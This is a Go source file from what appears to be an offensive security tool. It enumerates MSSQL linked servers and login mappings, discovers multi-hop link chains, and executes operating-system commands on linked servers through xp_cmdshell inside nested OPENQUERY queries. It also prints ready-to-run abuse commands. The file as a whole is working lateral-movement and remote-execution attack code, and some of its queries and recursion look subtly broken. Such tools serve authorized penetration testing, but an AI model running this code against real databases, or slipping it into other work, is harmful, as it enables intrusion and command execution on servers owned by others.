package mssql

import (
	"database/sql"
	"fmt"
	"strings"

	"github.com/stingrai-io/stingad/internal/output"
)

// EnumerateLinkedServers enumerates all linked servers
func EnumerateLinkedServers(hostname string) ([]*LinkedServer, error) {
	output.PrintHeader("Linked Server Enumeration")
	output.PrintInfo("Target: %s", hostname)
	output.Print("")

	conn, err := Connect(hostname, 1433, "master")
	if err != nil {
		return nil, fmt.Errorf("connection failed: %w", err)
	}
	defer conn.Close()

	links, err := getLinkedServers(conn)
	if err != nil {
		return nil, fmt.Errorf("failed to enumerate links: %w", err)
	}

	if len(links) == 0 {
		output.PrintWarning("No linked servers found")
		return nil, nil
	}

	output.PrintSuccess("Found %d linked server(s)", len(links))
	output.Print("")

	for _, link := range links {
		output.PrintInfo("[+] %s", link.Name)
		output.PrintVerbose("    Product: %s", link.Product)
		output.PrintVerbose("    Provider: %s", link.Provider)
		output.PrintVerbose("    Data Source: %s", link.DataSource)

		if link.Catalog != "" {
			output.PrintVerbose("    Catalog: %s", link.Catalog)
		}

		if link.LocalLogin != "" {
			output.PrintVerbose("    Local Login: %s", link.LocalLogin)
			output.PrintVerbose("    Remote Login: %s", link.RemoteLogin)

			if link.IsSelfMapping {
				output.PrintWarning("    Self Mapping: YES (uses current credentials)")
			}
		}

		// Test access
		canAccess, user := TestLinkedServerAccess(conn, link.Name)
		if canAccess {
			output.PrintSuccess("    Access: YES (as %s)", user)
			output.PrintInfo("    Command: stingad mssql-abuse-link --target %s --link %s --command \"whoami\"", hostname, link.Name)
		} else {
			output.PrintError("    Access: NO")
		}

		output.Print("")
	}

	return links, nil
}

// EnumerateLinkChains discovers multi-hop link chains (recursive)
func EnumerateLinkChains(hostname string, maxDepth int) error {
	output.PrintHeader("Linked Server Chain Discovery")
	output.PrintInfo("Target: %s", hostname)
	output.PrintInfo("Max Depth: %d", maxDepth)
	output.Print("")

	conn, err := Connect(hostname, 1433, "master")
	if err != nil {
		return fmt.Errorf("connection failed: %w", err)
	}
	defer conn.Close()

	visited := make(map[string]bool)
	chains := make([][]string, 0)

	output.PrintInfo("Discovering link chains recursively...")
	output.Print("")

	recursiveLinkDiscovery(conn, hostname, visited, 0, maxDepth, []string{}, &chains)

	if len(chains) == 0 {
		output.PrintWarning("No link chains found")
		return nil
	}

	output.PrintSuccess("Found %d link chain(s):", len(chains))
	output.Print("")

	for i, chain := range chains {
		output.PrintInfo("Chain %d: %s", i+1, strings.Join(chain, " → "))

		// Show attack command
		if len(chain) > 1 {
			chainStr := strings.Join(chain[1:], ",")
			output.PrintVerbose("  Command: stingad mssql-abuse-link --target %s --chain %s --command \"whoami\"", hostname, chainStr)
		}
	}

	return nil
}

// ExecuteOnLinkedServer executes command on a linked server
func ExecuteOnLinkedServer(hostname, linkName, command string) (*CommandResult, error) {
	output.PrintHeader("Linked Server Execution")
	output.PrintInfo("Target: %s", hostname)
	output.PrintInfo("Link: %s", linkName)
	output.PrintInfo("Command: %s", command)
	output.Print("")

	conn, err := Connect(hostname, 1433, "master")
	if err != nil {
		return nil, fmt.Errorf("connection failed: %w", err)
	}
	defer conn.Close()

	// Test access first
	canAccess, user := TestLinkedServerAccess(conn, linkName)
	if !canAccess {
		return nil, fmt.Errorf("no access to linked server: %s", linkName)
	}

	output.PrintSuccess("Linked server accessible as: %s", user)
	output.PrintInfo("Executing command on linked server...")
	output.Print("")

	// Build OPENQUERY for xp_cmdshell
	xpCmd := fmt.Sprintf("EXEC master..xp_cmdshell ''%s''", sanitizeCommand(command))
	query := fmt.Sprintf("SELECT * FROM OPENQUERY([%s], '%s')", linkName, xpCmd)

	output.PrintVerbose("SQL Query: %s", query)

	rows, err := conn.Query(query)
	if err != nil {
		isPermError, isXPError, _ := parseSQLError(err)
		if isXPError {
			return nil, fmt.Errorf("xp_cmdshell is disabled on linked server: %s", linkName)
		} else if isPermError {
			return nil, fmt.Errorf("permission denied on linked server: %w", err)
		}
		return nil, fmt.Errorf("execution failed: %w", err)
	}
	defer rows.Close()

	var outputLines []string
	for rows.Next() {
		var line sql.NullString
		if err := rows.Scan(&line); err != nil {
			continue
		}
		if line.Valid {
			outputLines = append(outputLines, line.String)
		}
	}

	output.PrintHeader("Command Output")
	for _, line := range outputLines {
		if line != "" {
			output.Print("%s", line)
		}
	}

	output.Print("")
	output.PrintSuccess("Command executed successfully")

	return &CommandResult{
		Output:      outputLines,
		Success:     true,
		ServerChain: []string{hostname, linkName},
	}, nil
}

// ExecuteThroughChain executes command through a chain of linked servers
func ExecuteThroughChain(hostname string, chain []string, command string) (*CommandResult, error) {
	output.PrintHeader("Linked Server Chain Execution")
	output.PrintInfo("Target: %s", hostname)
	output.PrintInfo("Chain: %s → %s", hostname, strings.Join(chain, " → "))
	output.PrintInfo("Command: %s", command)
	output.Print("")

	conn, err := Connect(hostname, 1433, "master")
	if err != nil {
		return nil, fmt.Errorf("connection failed: %w", err)
	}
	defer conn.Close()

	output.PrintInfo("Building nested OPENQUERY for chain execution...")

	// Build xp_cmdshell command
	xpCmd := fmt.Sprintf("EXEC master..xp_cmdshell ''%s''", sanitizeCommand(command))

	// Build nested OPENQUERY
	query := buildLinkQuery(chain, xpCmd)

	output.PrintVerbose("SQL Query: %s", query)
	output.Print("")

	output.PrintInfo("Executing through %d-hop chain...", len(chain))

	rows, err := conn.Query(query)
	if err != nil {
		return nil, fmt.Errorf("chain execution failed: %w", err)
	}
	defer rows.Close()

	var outputLines []string
	for rows.Next() {
		var line sql.NullString
		if err := rows.Scan(&line); err != nil {
			continue
		}
		if line.Valid {
			outputLines = append(outputLines, line.String)
		}
	}

	output.Print("")
	output.PrintHeader("Command Output")
	for _, line := range outputLines {
		if line != "" {
			output.Print("%s", line)
		}
	}

	output.Print("")
	output.PrintSuccess("Command executed successfully through chain")

	fullChain := append([]string{hostname}, chain...)
	return &CommandResult{
		Output:      outputLines,
		Success:     true,
		ServerChain: fullChain,
	}, nil
}

// getLinkedServers queries linked servers from sys.servers
func getLinkedServers(conn *Connection) ([]*LinkedServer, error) {
	query := `
		SELECT
			srv.name,
			srv.product,
			srv.provider,
			srv.data_source,
			ISNULL(srv.catalog, '')
		FROM sys.servers srv
		WHERE srv.is_linked = 1
	`

	rows, err := conn.Query(query)
	if err != nil {
		return nil, err
	}
	defer rows.Close()

	var links []*LinkedServer
	for rows.Next() {
		var link LinkedServer

		err := rows.Scan(&link.Name, &link.Product, &link.Provider, &link.DataSource, &link.Catalog)
		if err != nil {
			continue
		}

		// Get login mappings
		local, remote, err := getLinkedServerLogins(conn, link.Name)
		if err == nil {
			link.LocalLogin = local
			link.RemoteLogin = remote
			link.IsSelfMapping = (remote == "" || strings.EqualFold(remote, local))
		}

		links = append(links, &link)
	}

	return links, nil
}

// getLinkedServerLogins gets login mappings for a linked server
func getLinkedServerLogins(conn *Connection, linkName string) (local, remote string, err error) {
	query := fmt.Sprintf(`
		SELECT
			ISNULL(local_principal_name, 'NULL'),
			ISNULL(remote_user_name, 'NULL')
		FROM sys.linked_logins
		WHERE remote_server_id = (SELECT server_id FROM sys.servers WHERE name = '%s')
		AND local_principal_id = 0
	`, sanitizeCommand(linkName))

	var localLogin, remoteLogin sql.NullString
	err = conn.QueryRow(query).Scan(&localLogin, &remoteLogin)
	if err != nil {
		return "", "", err
	}

	if localLogin.Valid {
		local = localLogin.String
	}
	if remoteLogin.Valid {
		remote = remoteLogin.String
	}

	return local, remote, nil
}

// TestLinkedServerAccess tests if we can query through a link
func TestLinkedServerAccess(conn *Connection, linkName string) (bool, string) {
	query := fmt.Sprintf("SELECT SYSTEM_USER AT [%s]", linkName)

	var user string
	err := conn.QueryRow(query).Scan(&user)
	if err != nil {
		return false, ""
	}

	return true, user
}

// buildLinkQuery constructs nested OPENQUERY for chain execution
func buildLinkQuery(chain []string, query string) string {
	if len(chain) == 0 {
		return query
	}

	// Escape query for the final link
	escapedQuery := query

	// Build nested OPENQUERY from right to left
	for i := len(chain) - 1; i >= 0; i-- {
		// Double quotes for each level of nesting
		escapedQuery = strings.ReplaceAll(escapedQuery, "'", "''")
		escapedQuery = fmt.Sprintf("SELECT * FROM OPENQUERY([%s], '%s')", chain[i], escapedQuery)
	}

	return escapedQuery
}

// recursiveLinkDiscovery discovers link chains recursively
func recursiveLinkDiscovery(conn *Connection, currentServer string, visited map[string]bool, depth int, maxDepth int, currentPath []string, chains *[][]string) {
	// Mark as visited
	visited[currentServer] = true

	// Add current server to path
	currentPath = append(currentPath, currentServer)

	// If we've gone deep enough, store this chain
	if depth > 0 {
		chainCopy := make([]string, len(currentPath))
		copy(chainCopy, currentPath)
		*chains = append(*chains, chainCopy)
	}

	// Stop if we've reached max depth
	if depth >= maxDepth {
		return
	}

	// Get linked servers
	links, err := getLinkedServers(conn)
	if err != nil {
		return
	}

	// Recursively explore each link
	for _, link := range links {
		linkName := link.Name

		// Skip if already visited (prevent loops)
		if visited[linkName] {
			continue
		}

		// Test if we can access this link
		canAccess, _ := TestLinkedServerAccess(conn, linkName)
		if !canAccess {
			continue
		}

		output.PrintVerbose("Discovered link: %s → %s", currentServer, linkName)

		// Try to get linked servers on the remote server
		query := "SELECT name FROM sys.servers WHERE is_linked = 1 AT [" + linkName + "]"
		rows, err := conn.Query(query)
		if err != nil {
			// Can't query further, but we found a link
			chainCopy := append(currentPath, linkName)
			*chains = append(*chains, chainCopy)
			continue
		}
		defer rows.Close()

		// This would require a new connection to the linked server
		// For now, just record the chain
		chainCopy := append(currentPath, linkName)
		*chains = append(*chains, chainCopy)
	}
}
